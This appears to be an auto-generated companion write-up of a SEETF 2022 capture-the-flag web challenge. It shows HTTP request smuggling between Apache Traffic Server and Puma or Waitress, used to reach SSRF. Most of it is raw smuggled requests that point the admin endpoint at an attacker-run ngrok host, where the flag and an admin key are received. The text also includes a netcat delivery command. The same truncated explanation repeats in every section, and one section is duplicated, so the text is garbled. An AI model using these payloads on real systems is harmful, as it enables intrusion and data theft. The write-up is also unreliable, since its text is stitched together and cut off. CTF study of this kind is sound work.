# Flag Portal - Solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7422288E9D0B6C85`
> Repository: Social-Engineering-Experts/SEETF-2022-Public
> Original path: web/flagportal/solve.md
> Source: https://github.com/Social-Engineering-Experts/SEETF-2022-Public/blob/68714374f3d316a6cb89357e8149f85a89c2c78c/web/flagportal/solve.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** SEETF 2022 Public
**Difficulty:** 

## Description

Conditions that make this possible: ATS interprets "chunked" as chunked Puma ignores invalid / unsupported TE values First, we need to smuggle a request to /admin in flagportal to perform an SSRF. Here's how this works. For ATS: ATS interprets "chunked" as chunked. It sees the first two characters of DELETE, and interprets 0xDE as the chunk size. Using the padding header, we add enough bytes so that we have 0xDE bytes when we reach 0: x. The 0: x line is parsed as the chunk terminator. ATS only sees one request, GET /. For Puma: Puma ignores the invalid "chunked" transfer encoding. The content length of the first request is then 0. Puma sees two requests, GET / and DELETE /admin. By hosting

## Concept

Conditions that make this possible: ATS interprets "chunked" as chunked Puma ignores invalid / unsupported TE values First, we need to smuggle a request to /admin in flagportal to perform an SSRF. Here's how this works. For ATS: ATS interprets "chunked" as chunked. It sees the first two characters of DELETE, and interprets 0xDE as the chunk size. Using the padding header, we add enough bytes so that we have 0xDE bytes when we reach 0: x. The 0: x line is parsed as the chunk terminator. ATS only sees one request, GET /. For Puma: Puma ignores the invalid "chunked" transfer encoding. The content length of the first request is then 0. Puma sees two requests, GET / and DELETE /admin. By hosting

## Objective

Reproduce the documented solution for Flag Portal - Solution and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1) Between ATS and Puma
- 1) Between ATS and Puma (command 2)
- 2) Between ATS and Waitress
- 2) Between ATS and Waitress (command 2)

## Tools

netcat, python

## Phases

### analysis: 1) Between ATS and Puma

Conditions that make this possible: ATS interprets "chunked" as chunked Puma ignores invalid / unsupported TE values First, we need to smuggle a request to /admin in flagportal to perform an SSRF. Here's how this works. For ATS: ATS interprets "chunked" as chunked. It sees the first two characters of DELETE, and interprets 0xDE as the chunk size. Using the padding header, we add enough bytes so that we have 0xDE bytes when we reach 0: x. The 0: x line is parsed as the chunk terminator. ATS only

Documented artifact:
GET / HTTP/1.1
Host: example.com
Transfer-Encoding: "chunked"

DELETE /admin?backend=http://f754-42-60-216-15.ngrok.io HTTP/1.1
Host: example.com
Padding: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
0: x

**Expected:** gives us the first flag, <REDACTED_FLAG>.

### analysis: 1) Between ATS and Puma (command 2)

Conditions that make this possible: ATS interprets "chunked" as chunked Puma ignores invalid / unsupported TE values First, we need to smuggle a request to /admin in flagportal to perform an SSRF. Here's how this works. For ATS: ATS interprets "chunked" as chunked. It sees the first two characters of DELETE, and interprets 0xDE as the chunk size. Using the padding header, we add enough bytes so that we have 0xDE bytes when we reach 0: x. The 0: x line is parsed as the chunk terminator. ATS only

Documented artifact:
POST / HTTP/1.1
Host: f754-42-60-216-15.ngrok.io
User-Agent: Ruby
Content-Length: 37
Accept: */*
Accept-Encoding: gzip;q=1.0,deflate;q=0.6,identity;q=0.3
Admin-Key: spendable-snoring-character-ditzy-sepia-lazily
Content-Type: application/x-www-form-urlencoded
First-Flag: <REDACTED_FLAG>
X-Forwarded-For: {target_ip}
X-Forwarded-Proto: http

target=https%3A%2F%2Fbit.ly%2F3jzERNa

**Expected:** gives us the first flag, <REDACTED_FLAG>.

### analysis: 2) Between ATS and Waitress

Conditions that make this possible: ATS processes LF as line endings (instead of CRLF) Waitress allows LF in chunked extensions Notice a \n is added to the chunk extension. Since ATS processes the LF as the end-of-line, it sees the following: The second request is encapsulated in the chunked content of the first request. Waitress, on the other hand, would see both requests: python3 payload.py | nc localhost 8000 From our receiving server, we can see the flag: SEE{y4y_r3qu3st_smuggl1ng_1s_fun_e28

Documented artifact:
GET /api HTTP/1.1
Host: backend
Transfer-Encoding: chunked

2;[\n]xx
d9
0

POST /flag-plz HTTP/1.1
Host: backend
ADMIN-KEY: spendable-snoring-character-ditzy-sepia-lazily
Content-Type: application/x-www-form-urlencoded
Content-Length: 40

target=http://f754-42-60-216-15.ngrok.io

0

### analysis: 2) Between ATS and Waitress (command 2)

Conditions that make this possible: ATS processes LF as line endings (instead of CRLF) Waitress allows LF in chunked extensions Notice a \n is added to the chunk extension. Since ATS processes the LF as the end-of-line, it sees the following: The second request is encapsulated in the chunked content of the first request. Waitress, on the other hand, would see both requests: python3 payload.py | nc localhost 8000 From our receiving server, we can see the flag: SEE{y4y_r3qu3st_smuggl1ng_1s_fun_e28

Documented artifact:
GET /api HTTP/1.1
Host: backend
Transfer-Encoding: chunked

2
xx
d9
0

POST /flag-plz HTTP/1.1
Host: backend
ADMIN-KEY: spendable-snoring-character-ditzy-sepia-lazily
Content-Type: application/x-www-form-urlencoded
Content-Length: 40

target=http://f754-42-60-216-15.ngrok.io

0

### analysis: 2) Between ATS and Waitress (command 3)

Conditions that make this possible: ATS processes LF as line endings (instead of CRLF) Waitress allows LF in chunked extensions Notice a \n is added to the chunk extension. Since ATS processes the LF as the end-of-line, it sees the following: The second request is encapsulated in the chunked content of the first request. Waitress, on the other hand, would see both requests: python3 payload.py | nc localhost 8000 From our receiving server, we can see the flag: SEE{y4y_r3qu3st_smuggl1ng_1s_fun_e28

Documented artifact:
GET /api HTTP/1.1
Host: backend
Transfer-Encoding: chunked

2
d9
0

POST /flag-plz HTTP/1.1
Host: backend
ADMIN-KEY: spendable-snoring-character-ditzy-sepia-lazily
Content-Type: application/x-www-form-urlencoded
Content-Length: 40

target=http://f754-42-60-216-15.ngrok.io

0

### analysis: 1) Between ATS and Puma

Conditions that make this possible: ATS interprets "chunked" as chunked Puma ignores invalid / unsupported TE values First, we need to smuggle a request to /admin in flagportal to perform an SSRF. Here's how this works. For ATS: ATS interprets "chunked" as chunked. It sees the first two characters of DELETE, and interprets 0xDE as the chunk size. Using the padding header, we add enough bytes so that we have 0xDE bytes when we reach 0: x. The 0: x line is parsed as the chunk terminator. ATS only

Documented artifact:
GET /home HTTP/1.1
Host: example.com
Transfer-Encoding: "chunked"

DELETE /admin?backend=http://f754-42-60-216-15.ngrok.io HTTP/1.1
Host: example.com
Padding: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
0: x

**Expected:** gives us the first flag, <REDACTED_FLAG>.

## Source

- Repository: `Social-Engineering-Experts/SEETF-2022-Public`
- Path: `web/flagportal/solve.md`
- Commit: `68714374f3d316a6cb89357e8149f85a89c2c78c`
- URL: https://github.com/Social-Engineering-Experts/SEETF-2022-Public/blob/68714374f3d316a6cb89357e8149f85a89c2c78c/web/flagportal/solve.md
- Source: https://github.com/Social-Engineering-Experts/SEETF-2022-Public/blob/68714374f3d316a6cb89357e8149f85a89c2c78c/web/flagportal-revenge/solve.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
